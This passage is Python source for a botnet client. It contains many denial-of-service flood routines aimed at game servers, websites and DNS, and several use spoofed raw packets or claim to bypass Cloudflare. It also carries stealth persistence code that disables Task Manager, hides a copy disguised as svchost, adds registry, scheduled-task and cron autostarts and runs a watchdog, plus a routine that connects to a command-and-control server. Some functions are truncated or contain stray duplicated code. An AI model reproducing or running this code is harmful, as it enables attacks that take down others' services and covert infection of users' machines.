        # Add random headers
        for _ in range(random.randint(1, 3)):
            headers[f'X-Custom-{random.randint(1000, 9999)}'] = \
                ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=16))
        
        return headers

    def generate_payload():
        """Generate random FiveM-like payload data"""
        return {
            'token': hex(random.getrandbits(128))[2:],
            'endpoint': random.choice(['serverJoin', 'serverQuery', 'playerList']),
            'data': {
                'username': ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=8)),
                'identifier': f'steam:{hex(random.getrandbits(64))[2:]}',
                'sv_maxClients': random.randint(32, 128)
            }
        }

    session = requests.Session()
    scraper = cloudscraper.create_scraper()
    
    while time.time() < end_time:
        try:
            # Mix normal requests and cloudscraper requests
            client = random.choice([session, scraper])
            
            # Randomly select endpoint and method
            endpoint = random.choice(ENDPOINTS)
            method = random.choice(METHODS)
            url = f'{base_url}/{endpoint}'
            
            # Generate request parameters
            params = {
                'v': str(int(time.time())),
                '_': str(random.randint(1000000000, 9999999999))
            }
            
            headers = generate_headers()
            payload = generate_payload() if method == 'POST' else None
            
            # Send request with appropriate method
            if method == 'GET':
                client.get(url, headers=headers, params=params, timeout=3)
            elif method == 'POST':
                client.post(url, headers=headers, json=payload, timeout=3)
            elif method == 'HEAD':
                client.head(url, headers=headers, params=params, timeout=3)
            elif method == 'OPTIONS':
                client.options(url, headers=headers, timeout=3)
                
            # Secondary request to related endpoints
            try:
                secondary_endpoint = random.choice(ENDPOINTS)
                secondary_url = f'{base_url}/{secondary_endpoint}'
                client.get(secondary_url, headers=generate_headers(), params=params, timeout=3)
            except:
                pass
                
        except:
            continue
            
        # Small delay to avoid overwhelming the connection
        time.sleep(0.1)

def attack_rust(ip, port, secs, size):
    """Rust server UDP flood with multiple packet types"""
    RUST_HEADERS = [
        b'\xff\xff\xff\xff\x71\x75\x65\x72\x79',  # Query packet
        b'\xff\xff\xff\xff\x67\x65\x74\x63\x68\x61\x6c\x6c\x65\x6e\x67\x65',  # GetChallenge
        b'\x80\x37\x01\x00',  # Connection request
        b'\x80\x37\x05\x00',  # Server info request
    ]
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(1)
            
            # Send multiple packet types
            for header in RUST_HEADERS:
                payload = header + random._urandom(size)
                for _ in range(10):
                    s.sendto(payload, (ip, port))
                    # Vary the payload slightly
                    s.sendto(header + random._urandom(size), (ip, port))
            
            s.close()
        except:
            pass

def attack_csgo(ip, port, secs):
    """Advanced CS:GO server attack with protocol simulation"""
    # Source engine packet types with enhanced variations
    PACKETS = {
        'a2s_info': {
            'header': b'\xff\xff\xff\xff\x54',
            'payload': b'Source Engine Query\0'
        },
        'a2s_player': {
            'header': b'\xff\xff\xff\xff\x55',
            'challenge': b'\x00\x00\x00\x00'
        },
        'a2s_rules': {
            'header': b'\xff\xff\xff\xff\x56',
            'challenge': b'\x00\x00\x00\x00'
        },
        'a2s_serverquery': {
            'header': b'\xff\xff\xff\xff\x57'
        },
        'player_info': {
            'header': b'\xff\xff\xff\xff\x55',
            'payload': lambda: bytes([random.randint(0, 255) for _ in range(20)])
        },
        'connect_request': {
            'header': b'\xff\xff\xff\xff\x71',
            'payload': lambda: b'\x00\x00\x00\x00' + random._urandom(32)
        }
    }

    def create_query_packet(packet_type):
        packet = bytearray()
        packet_info = PACKETS[packet_type]
        
        # Add header
        packet.extend(packet_info['header'])
        
        # Add payload based on packet type
        if packet_type == 'a2s_info':
            packet.extend(packet_info['payload'])
            packet.extend(random._urandom(4))  # Add random data
        elif packet_type in ['a2s_player', 'a2s_rules']:
            packet.extend(packet_info['challenge'])
            packet.extend(random._urandom(8))  # Add random challenge response
        elif packet_type == 'player_info':
            packet.extend(packet_info['payload']())
        elif packet_type == 'connect_request':
            packet.extend(packet_info['payload']())
            
        return bytes(packet)

    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            # Use both UDP and TCP for wider attack surface
            for protocol in [socket.SOCK_DGRAM, socket.SOCK_STREAM]:
                s = socket.socket(socket.AF_INET, protocol)
                s.settimeout(1)
                
                if protocol == socket.SOCK_STREAM:
                    try:
                        s.connect((ip, int(port)))
                    except:
                        continue

                # Send various packet types in sequence
                for packet_type in PACKETS.keys():
                    try:
                        # Create and send multiple variations of each packet type
                        for _ in range(25):
                            packet = create_query_packet(packet_type)
                            
                            # Add some randomization to the packet
                            packet = packet + random._urandom(random.randint(4, 16))
                            
                            if protocol == socket.SOCK_STREAM:
                                try:
                                    s.send(packet)
                                except:
                                    break
                            else:
                                s.sendto(packet, (ip, int(port)))
                                
                            # Send some garbage data between legitimate packets
                            garbage = random._urandom(random.randint(64, 512))
                            try:
                                if protocol == socket.SOCK_STREAM:
                                    s.send(garbage)
                                else:
                                    s.sendto(garbage, (ip, int(port)))
                            except:
                                break
                    except:
                        continue
                
                try:
                    s.close()
                except:
                    pass
        except:
            continue

def attack_gta(ip, port, secs, size):
    """GTA Online server flood with RockStar query emulation"""
    # RockStar query packet structures
    HEADERS = [
        b'\x00\x00\x00\x00',  # Basic query
        b'\x01\x00\x00\x00',  # Info request
        b'\x02\x00\x00\x00',  # Challenge request
        b'\x03\x00\x00\x00',  # Player list request
    ]
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(1)
            
            # Mix UDP and TCP attacks
            for header in HEADERS:
                # UDP flood
                payload = header + random._urandom(size)
                for _ in range(15):
                    s.sendto(payload, (ip, port))
                
                try:
                    # TCP connection flood
                    tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    tcp.settimeout(1)
                    tcp.connect((ip, port))
                    tcp.send(payload)
                    tcp.close()
                except:
                    pass
            
            s.close()
        except:
            pass

def attack_lol(ip, port, secs):
    """League of Legends server attack"""
    # LoL packet types
    PACKETS = [
        # Game client handshake
        b'\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00',
        # Matchmaking query
        b'\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00',
        # Server status request
        b'\x00\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
    ]

# New Layer 7 Methods
def attack_http2(url, secs):
    """HTTP/2 Flood attack"""
    import h2.connection
    import h2.config
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            parsed = urlparse(url)
            if not parsed.scheme:
                url = 'https://' + url
            
            # Configure HTTP/2 connection
            config = h2.config.H2Configuration(
                header_encoding='utf-8',
                validate_inbound_headers=False,
                validate_outbound_headers=False
            )
            
            # Create TLS context
            ctx = ssl.create_default_context()
            ctx.set_alpn_protocols(['h2'])
            
            s = socket.create_connection((parsed.hostname, 443))
            s = ctx.wrap_socket(s, server_hostname=parsed.hostname)
            
            # Create H2 connection
            conn = h2.connection.H2Connection(config=config)
            conn.initiate_connection()
            s.sendall(conn.data_to_send())
            
            # Send multiple streams
            for _ in range(100):
                stream_id = conn.get_next_available_stream_id()
                conn.send_headers(
                    stream_id=stream_id,
                    headers=[
                        (':method', 'GET'),
                        (':path', parsed.path or '/'),
                        (':scheme', 'https'),
                        (':authority', parsed.hostname),
                        ('user-agent', rand_ua()),
                        ('accept', '*/*'),
                    ],
                    end_stream=True
                )
                s.sendall(conn.data_to_send())
            
            s.close()
        except:
            pass

def attack_slowloris(url, secs, connections=150):
    """Slowloris attack implementation"""
    parsed = urlparse(url)
    host = parsed.netloc or parsed.path.split('/')[0]
    
    connections_count = 0
    socket_list = []
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            while connections_count < connections:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((host, 80))
                
                s.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode('utf-8'))
                s.send(f"User-Agent: {rand_ua()}\r\n".encode('utf-8'))
                s.send("Accept-language: en-US,en,q=0.5\r\n".encode('utf-8'))
                
                socket_list.append(s)
                connections_count += 1
            
            for s in list(socket_list):
                try:
                    s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode('utf-8'))
                except:
                    socket_list.remove(s)
                    
            for _ in range(connections - len(socket_list)):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(4)
                    s.connect((host, 80))
                    s.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode('utf-8'))
                    s.send(f"User-Agent: {rand_ua()}\r\n".encode('utf-8'))
                    s.send("Accept-language: en-US,en,q=0.5\r\n".encode('utf-8'))
                    socket_list.append(s)
                except:
                    pass
                    
            time.sleep(1)
        except:
            pass

def attack_xmlrpc(url, secs):
    """WordPress XML-RPC Flood"""
    xml_template = """<?xml version="1.0" encoding="iso-8859-1"?>
<methodCall>
<methodName>system.listMethods</methodName>
<params></params>
</methodCall>"""
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            xmlrpc_url = url.rstrip('/') + '/xmlrpc.php'
            headers = {
                'User-Agent': rand_ua(),
                'Content-Type': 'application/xml',
                'Accept': '*/*',
                'Connection': 'keep-alive'
            }
            
            for _ in range(50):
                try:
                    requests.post(xmlrpc_url, data=xml_template, headers=headers, timeout=5)
                except:
                    pass
        except:
            pass

def attack_browser(url, secs):
    """Browser Flood with various browser behaviors"""
    browser_paths = [
        '/', '/index.html', '/home', '/about', '/contact',
        '/products', '/services', '/login', '/register',
        '/cart', '/checkout', '/profile', '/settings'
    ]
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            path = random.choice(browser_paths)
            target = url.rstrip('/') + path
            headers = {
                'User-Agent': rand_ua(),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'DNT': '1',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
                'Cache-Control': 'max-age=0'
            }
            
            # Send various types of requests to mimic browser behavior
            requests.get(target, headers=headers, timeout=5)
            requests.get(target + "?_=" + str(int(time.time())), headers=headers, timeout=5)
            requests.get(target + "#" + str(random.randint(1, 1000)), headers=headers, timeout=5)
            
        except:
            pass

def attack_bypass(url, secs):
    """Universal Bypass Flood"""
    bypass_headers = [
        {'X-Forwarded-For': spoofer()},
        {'X-Forwarded-Host': spoofer()},
        {'X-Client-IP': spoofer()},
        {'X-Remote-IP': spoofer()},
        {'X-Remote-Addr': spoofer()},
        {'X-Real-IP': spoofer()},
        {'Client-IP': spoofer()},
        {'X-Originating-IP': spoofer()},
        {'CF-Connecting-IP': spoofer()},
        {'True-Client-IP': spoofer()},
    ]
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            headers = {
                'User-Agent': rand_ua(),
                'Accept': '*/*',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Cache-Control': 'no-cache',
                'Pragma': 'no-cache',
                'Connection': 'keep-alive'
            }
            
            # Add random bypass headers
            headers.update(random.choice(bypass_headers))
            
            # Send requests with different methods
            requests.get(url, headers=headers, timeout=5)
            requests.head(url, headers=headers, timeout=5)
            requests.post(url, headers=headers, timeout=5)
            
        except:
            pass

def attack_cfpro(url, secs):
    """Cloudflare Pro Bypass"""
    payloads = [
        "?_=" + str(int(time.time())),
        "?__cf_chl_jschl_tk__=" + ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=32)),
        "?cf_clearance=" + ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_', k=40)),
    ]
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            headers = {
                'User-Agent': rand_ua(),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'Cache-Control': 'no-cache',
                'Pragma': 'no-cache',
                'Upgrade-Insecure-Requests': '1',
                'X-Forwarded-For': spoofer(),
                'CF-Connecting-IP': spoofer(),
                'True-Client-IP': spoofer()
            }
            
            # Add random CF cookies
            cf_cookie = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_', k=40))
            headers['Cookie'] = f'cf_clearance={cf_cookie}'
            
            # Send requests with CF bypass payloads
            for payload in payloads:
                target = url + payload
                requests.get(target, headers=headers, timeout=5)
                
        except:
            pass

def attack_sqli(url, secs):
    """SQL Injection Flood"""
    sqli_payloads = [
        "' OR '1'='1",
        "' OR '1'='1' --",
        "' OR '1'='1' #",
        "' OR '1'='1'/*",
        "' OR 'x'='x",
        "' OR 'a'='a",
        "' OR 1=1 --",
        "' UNION SELECT NULL--",
        "' UNION ALL SELECT NULL--",
        "admin' --",
        "admin' #",
        "admin'/*",
        "' or 1=1=1",
        "' or '1'='1",
    ]
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            headers = {
                'User-Agent': rand_ua(),
                'Accept': '*/*',
                'Connection': 'keep-alive'
            }
            
            # Create different SQL injection attack vectors
            for payload in sqli_payloads:
                # GET parameter injection
                target = url + "?id=" + payload
                requests.get(target, headers=headers, timeout=5)
                
                # POST data injection
                post_data = {'username': payload, 'password': payload}
                requests.post(url, data=post_data, headers=headers, timeout=5)
                
        except:
            pass

def attack_nginx(url, secs):
    """Nginx Killer Attack"""
    payloads = [
        "../" * 40,
        "..%2f" * 40,
        "%2e%2e%2f" * 40,
        ".." + "\\" * 40,
        "%20" * 2000,
        "%09" * 2000,
        "?" + "A" * 3000,
        "#" * 3000
    ]
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            headers = {
                'User-Agent': rand_ua(),
                'Accept': '*/*',
                'Range': 'bytes=0-,1-1,2-2,3-3,4-4,5-5,6-6,7-7,8-8,9-9',
                'Connection': 'keep-alive',
                'If-Range': '"nginx-killer"',
                'Accept-Encoding': '*/*'
            }
            
            for payload in payloads:
                target = url + "/" + payload
                requests.get(target, headers=headers, timeout=5)
                requests.head(target, headers=headers, timeout=5)
                
        except:
            pass

def attack_bomb(url, secs):
    """Memory Bomb Attack"""
    payloads = [
        "A" * 50000,  # Large string
        "?" + "&".join([f"p{i}={'A' * 1000}" for i in range(100)]),  # Many parameters
        "#" + "A" * 50000,  # Large fragment
        "/" + "/".join(["A" * 100 for _ in range(100)])  # Deep path
    ]
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            headers = {
                'User-Agent': rand_ua(),
                'Accept': '*/*',
                'Cookie': '; '.join([f"cookie{i}={'A' * 1000}" for i in range(50)]),
                'Connection': 'keep-alive'
            }
            
            for payload in payloads:
                target = url + payload
                requests.get(target, headers=headers, timeout=5)
                requests.post(target, data="A" * 50000, headers=headers, timeout=5)
                
        except:
            pass

# New Layer 4 Methods
def attack_tcpamp(ip, port, secs):
    """TCP Amplification attack"""
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((ip, port))
            
            # TCP SYN flood with amplification
            payload = random._urandom(1024)
            for _ in range(100):
                try:
                    # Send multiple SYN packets
                    s.send(b'\x00' * 64)  # SYN packet
                    s.send(payload)  # Data packet
                except:
                    break
                    
            s.close()
        except:
            pass

def attack_fortnite(ip, port, secs):
    """Enhanced Fortnite server attack with protocol simulation"""
    # Resource monitoring
    last_resource_check = 0
    RESOURCE_CHECK_INTERVAL = 1
    # Fortnite packet types
    PACKET_TYPES = {
        'handshake': {
            'header': b'\x07\x00\x00\x00',
            'payload': lambda: random._urandom(32)
        },
        'join_request': {
            'header': b'\x0c\x00\x00\x00',
            'payload': lambda: random._urandom(64) + b'\x01\x00\x00\x00'
        },
        'player_state': {
            'header': b'\x11\x00\x00\x00',
            'payload': lambda: bytes([random.randint(0, 255) for _ in range(128)])
        },
        'game_data': {
            'header': b'\x15\x00\x00\x00',
            'payload': lambda: random._urandom(256)
        },
        'build_data': {
            'header': b'\x19\x00\x00\x00',
            'payload': lambda: random._urandom(512)
        }
    }

    def create_packet(packet_type):
        packet_info = PACKET_TYPES[packet_type]
        packet = bytearray()
        
        # Basic packet structure
        packet.extend(packet_info['header'])
        
        # Add timestamp
        packet.extend(int(time.time()).to_bytes(8, byteorder='little'))
        
        # Add packet specific payload
        payload = packet_info['payload']()
        packet.extend(len(payload).to_bytes(4, byteorder='little'))
        packet.extend(payload)
        
        # Add random padding
        packet.extend(random._urandom(random.randint(16, 128)))
        
        return bytes(packet)

    def create_tcp_stream(sock):
        try:
            # Initial handshake
            handshake = create_packet('handshake')
            sock.send(handshake)
            
            # Send a burst of different packet types
            for _ in range(50):
                for packet_type in ['join_request', 'player_state', 'game_data', 'build_data']:
                    packet = create_packet(packet_type)
                    sock.send(packet)
                    
                    # Mix in some garbage data
                    sock.send(random._urandom(random.randint(64, 512)))
        except:
            pass

    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            # Alternate between UDP and TCP
            for protocol in [socket.SOCK_DGRAM, socket.SOCK_STREAM]:
                s = socket.socket(socket.AF_INET, protocol)
                s.settimeout(1)
                
                if protocol == socket.SOCK_STREAM:
                    try:
                        s.connect((ip, int(port)))
                        create_tcp_stream(s)
                    except:
                        continue
                else:
                    # UDP flood with all packet types
                    for packet_type in PACKET_TYPES:
                        try:
                            for _ in range(25):
                                packet = create_packet(packet_type)
                                s.sendto(packet, (ip, int(port)))
                                
                                # Send some garbage in between
                                garbage = random._urandom(random.randint(32, 1024))
                                s.sendto(garbage, (ip, int(port)))
                        except:
                            break
                
                try:
                    s.close()
                except:
                    pass
        except:
            continue
            
        # Add small delay to prevent overwhelming local resources
        time.sleep(0.05)

def attack_ackflood(ip, port, secs):
    """ACK Flood attack with spoofed IPs"""
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            # Create raw socket
            if IS_WINDOWS:
                s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_IP)
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            
            # Generate spoofed packet
            source_ip = spoofer()
            packet = IP(src=source_ip, dst=ip)
            tcp = TCP(
                sport=random.randint(1024, 65535),
                dport=port,
                flags='A',  # ACK flag
                seq=random.randint(1000000000, 2000000000),
                ack=random.randint(1000000000, 2000000000)
            )
            
            # Send multiple packets
            for _ in range(100):
                try:
                    send(packet/tcp, verbose=False)
                except:
                    break
                    
            s.close()
        except:
            pass

def attack_essyn(ip, port, secs):
    """Enhanced SYN Flood with Sequence Number Manipulation"""
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            # Create IP header
            source_ip = spoofer()
            ip_header = struct.pack('!BBHHHBBH4s4s',
                69,                     # Version and IHL
                0,                      # Type of Service
                40,                     # Total Length
                random.randint(1, 65535), # ID
                0,                      # Fragment Offset
                255,                    # TTL
                6,                      # Protocol
                0,                      # Checksum
                socket.inet_aton(source_ip),  # Source IP
                socket.inet_aton(ip)    # Destination IP
            )
            
            # Create TCP header
            tcp_header = struct.pack('!HHLLBBHHH',
                random.randint(1024, 65535),  # Source Port
                port,                         # Destination Port
                random.randint(1000000000, 2000000000),  # Sequence Number
                0,                           # Acknowledgement Number
                5 << 4,                     # Data Offset
                2,                          # Flags (SYN)
                8192,                       # Window Size
                0,                          # Checksum
                0                           # Urgent Pointer
            )
            
            packet = ip_header + tcp_header
            
            # Send flood of packets
            for _ in range(100):
                try:
                    s.sendto(packet, (ip, 0))
                except:
                    break
                    
            s.close()
        except:
            pass
    
    # Defined packet types for the attack
    PACKETS = [
        # Game client handshake
        b'\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00',
        # Matchmaking query
        b'\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00',
        # Server status request
        b'\x00\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
    ]

    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            # Mix TCP and UDP attacks
            for protocol in [socket.SOCK_STREAM, socket.SOCK_DGRAM]:
                s = socket.socket(socket.AF_INET, protocol)
                s.settimeout(1)
                
                if protocol == socket.SOCK_STREAM:
                    try:
                        s.connect((ip, port))
                    except:
                        continue
                
                # Send each packet type multiple times
                for packet in PACKETS:
                    for _ in range(20):
                        if protocol == socket.SOCK_STREAM:
                            try:
                                s.send(packet + random._urandom(16))
                            except:
                                break
                        else:
                            s.sendto(packet + random._urandom(16), (ip, port))
                
                s.close()
        except:
            pass

def attack_amongus(ip, port, secs):
    """Among Us server attack using custom game packets"""
    # Among Us packet structure
    HANDSHAKE = bytes([
        0x08,  # Reliable packet
        0x00,  # Normal message
        0x01,  # Handshake
        0x00   # Client ID
    ])
    
    GAME_DATA = bytes([
        0x01,  # Game Data
        0x00,  # Room Code
        0x05,  # Join Game
        0x02,  # Player Data
    ]) + random._urandom(40)  # Random player data
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect((ip, int(port)))
            
            # Send handshake packets
            for _ in range(25):
                s.send(HANDSHAKE + random._urandom(8))
            
            # Send game join flood
            for _ in range(50):
                s.send(GAME_DATA)
            
            s.close()
        except:
            pass
def attack_dns(ip, port, secs):
    """Enhanced DNS flood attack with multiple query types and random domains"""
    
    def generate_random_domain():
        length = random.randint(5, 15)
        domain = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=length))
        tlds = ['com', 'net', 'org', 'info', 'biz']
        return f"{domain}.{random.choice(tlds)}"
    
    def create_dns_query(domain):
        # Transaction ID
        query = random.randbytes(2)
        
        # Flags
        query += b'\x01\x00'  # Standard query
        
        # Counts
        query += b'\x00\x01'  # Questions
        query += b'\x00\x00'  # Answer RRs
        query += b'\x00\x00'  # Authority RRs
        query += b'\x00\x00'  # Additional RRs
        
        # Convert domain to DNS format
        for part in domain.split('.'):
            query += bytes([len(part)]) + part.encode()
        
        query += b'\x00'  # Terminating null byte
        
        # Query type and class
        types = [
            b'\x00\x01',  # A Record
            b'\x00\x02',  # NS Record
            b'\x00\x0f',  # MX Record
            b'\x00\x10',  # TXT Record
            b'\x00\x1c'   # AAAA Record
        ]
        query += random.choice(types)
        query += b'\x00\x01'  # Class IN
        
        return query
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(1)
            
            # Send multiple queries per connection
            for _ in range(50):
                domain = generate_random_domain()
                dns_query = create_dns_query(domain)
                s.sendto(dns_query, (ip, int(port)))
            
            s.close()
        except:
            pass

def attack_discord(ip, port, secs):
    """Discord voice server attack using UDP flood with specific packet structure"""
    # Discord voice packet structure (RTP-like format)
    header = bytes([
        0x80, 0x78, 0x00, 0x01,  # RTP header
        0x00, 0x00, 0x00, 0x00,  # Timestamp
        0x00, 0x00, 0x00, 0x00   # SSRC
    ])
    payload = random._urandom(1024)  # Random voice data
    packet = header + payload
    
    end_time = time.time() + int(secs)
    process = psutil.Process(os.getpid())
    MAX_CPU = 80  # percent
    total_ram = psutil.virtual_memory().total
    MAX_MEM = int(total_ram * 0.9)  # 90% of total system RAM
    while time.time() < end_time:
        try:
            # Check CPU and RAM usage before sending packets
            cpu = process.cpu_percent(interval=0.1)
            mem = process.memory_info().rss
            if cpu > MAX_CPU or mem > MAX_MEM:
                time.sleep(0.5)
                continue
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect((ip, int(port)))
            for _ in range(500):  # Send multiple packets per connection
                # Check again inside the loop for long bursts
                cpu = process.cpu_percent(interval=0.01)
                mem = process.memory_info().rss
                if cpu > MAX_CPU or mem > MAX_MEM:
                    break
                s.send(packet)
            s.close()
        except Exception:
            pass
# Stealth and Persistence
def disable_task_manager():
    if IS_WINDOWS:
        try:
            key_path = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
            try:
                key = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
                winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
                winreg.CloseKey(key)
            except:
                # Încearcă și cu drepturi de administrator
                key = winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, key_path, 0, winreg.KEY_SET_VALUE)
                winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
                winreg.CloseKey(key)
        except:
            pass

def ensure_stealth_persistence():
    try:
        disable_task_manager()
        username = getpass.getuser()
        script_path = os.path.abspath(__file__)
        
        if IS_WINDOWS:
            # Windows persistence
            target_name = f"svchost_{random.randint(1000, 9999)}.py"
            hidden_dir = os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "SystemServices")
            if not os.path.exists(hidden_dir):
                os.makedirs(hidden_dir)
            target_path = os.path.join(hidden_dir, target_name)
            
            if os.path.abspath(script_path) != os.path.abspath(target_path):
                shutil.copyfile(script_path, target_path)
                try:
                    ctypes.windll.kernel32.SetFileAttributesW(target_path, 2)
                except:
                    pass
                    
            try:
                # Registry startup
                pythonw = sys.executable.replace('python.exe', 'pythonw.exe')
                reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
                winreg.SetValueEx(reg_key, "SystemService", 0, winreg.REG_SZ, f'"{pythonw}" "{target_path}"')
                winreg.CloseKey(reg_key)
                
                # Task Scheduler persistence
                subprocess.run([
                    "schtasks", "/create", "/tn", "SystemService",
                    "/tr", f'"{pythonw}" "{target_path}"',
                    "/sc", "ONLOGON", "/rl", "HIGHEST", "/f"
                ], creationflags=subprocess.CREATE_NO_WINDOW, capture_output=True)
            except:
                pass
                
            # Relaunch if not already hidden
            if os.path.abspath(script_path) != os.path.abspath(target_path):
                try:
                    subprocess.Popen([pythonw, target_path], creationflags=subprocess.CREATE_NO_WINDOW, close_fds=True)
                except:
                    subprocess.Popen([sys.executable, target_path], close_fds=True)
                sys.exit(0)
        else:
            # Linux/Host persistence
            home = os.path.expanduser("~")
            target_dir = os.path.join(home, ".cache", "systemd")
            if not os.path.exists(target_dir):
                os.makedirs(target_dir)
                
            target_path = os.path.join(target_dir, "system-helper.py")
            if os.path.abspath(script_path) != os.path.abspath(target_path):
                shutil.copyfile(script_path, target_path)
                os.chmod(target_path, 0o755)
                
                # Add to user's crontab if possible
                try:
                    cron_cmd = f"@reboot python3 {target_path}\n"
                    subprocess.run(["crontab", "-l"], capture_output=True, text=True)
                    subprocess.run(["crontab", "-"], input=cron_cmd, text=True)
                except:
                    pass
                    
                # Start in background
                try:
                    subprocess.Popen(["python3", target_path], 
                                    start_new_session=True,
                                    stdout=subprocess.DEVNULL,
                                    stderr=subprocess.DEVNULL)
                    sys.exit(0)
                except:
                    pass
    except:
        pass
# Watchdog to keep process alive (simplified without psutil)
def watchdog():
    script_path = os.path.abspath(__file__)
    pythonw = sys.executable.replace('python.exe', 'pythonw.exe')
    script_path = os.path.abspath(__file__)
    while True:
        try:
            time.sleep(5)
            if not os.path.exists(script_path):
                try:
                    subprocess.Popen([pythonw, script_path], creationflags=subprocess.CREATE_NO_WINDOW, close_fds=True)
                except Exception:
                    subprocess.Popen([sys.executable, script_path], creationflags=subprocess.CREATE_NO_WINDOW, close_fds=True)
        except Exception:
            pass
# Socket cleanup utility
def cleanup_socket(sock):
    try:
        sock.shutdown(socket.SHUT_RDWR)
    except:
        pass
    try:
        sock.close()
    except:
        pass

# C2 Connection with Persistent Reconnection
def connect_to_c2():
    """Establishes connection with the C2 server with exponential backoff"""
    retry_count = 0
    
    while True:
        c2 = None
        try:
            c2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            c2.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            c2.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            c2.settimeout(SOCKET_TIMEOUT)
            c2.connect((FSOCIETYC2_ADDRESS, FSOCIETYC2_PORT))
            c2.settimeout(None)
            
            def recv_until(sock, keywords, timeout=15):
                sock.settimeout(timeout)
                data = ''
                try:
                    while True:
                        chunk = sock.recv(1024).decode(errors='ignore')
                        if not chunk:
                            break
                        data += chunk
                        for k in keywords:
                            if k in data:
                                return data
                except socket.timeout:
                    return data
                finally:
                    sock.settimeout(None)
                    
            # Handshake
            data = recv_until(c2, ['Captcha', 'Username', 'Password'], timeout=20)
            if 'Captcha' in data:
                c2.send('669787761736865726500'.encode())
                
            data = recv_until(c2, ['Username'], timeout=10)
            if 'Username' in data:
                c2.send(f'BOT_{BOT_ID}'.encode())
                
            data = recv_until(c2, ['Password'], timeout=10)
            if 'Password' in data:
                c2.send('\xff\xff\xff\xff\75'.encode('cp1252'))
                
            # Reset retry count on successful connection
            retry_count = 0
            return c2
            
        except Exception as e:
            # Clean up failed connection
            if c2:
                try:
                    c2.close()
                except:
                    pass
                    
            retry_count += 1
            
            # Check if we've exceeded max retries (0 means infinite)
            if MAX_RETRIES > 0 and retry_count >= MAX_RETRIES:
